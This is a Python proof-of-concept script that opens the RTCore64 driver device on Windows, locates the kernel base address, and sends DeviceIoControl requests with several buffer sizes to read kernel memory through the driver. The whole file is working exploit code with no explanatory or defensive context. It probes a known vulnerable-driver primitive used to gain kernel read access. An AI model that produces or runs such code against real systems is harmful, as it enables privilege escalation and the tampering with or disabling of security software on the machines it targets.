import ctypes, ctypes.wintypes as wt, struct
log = open("poc.txt", "w")
def p(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True); log.write(s + "\n"); log.flush()
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi")
k32.CreateFileW.restype = wt.HANDLE
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
kbase = arr[0]
p("kbase", hex(kbase))
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
p("dev", h, "err", ctypes.get_last_error())
for insz, outsz in ((0x28,0x2C),(0x2C,0x2C),(0x30,0x30),(0x28,0x28),(0x24,0x2C)):
    p("in %#x out %#x" % (insz, outsz))
    req = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", req, 0x08, kbase - 1)
    struct.pack_into("<I", req, 0x14, 1)
    struct.pack_into("<I", req, 0x18, 4)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, 0x80002048, req, insz, req, outsz, ctypes.byref(out), None)
    err = ctypes.get_last_error()
    p("   ->", ok, err, "val", bytes(req[0x1C:0x20]).hex(), "req", bytes(req[:0x24]).hex())
    if ok:
        p("   HIT"); break
p("done")
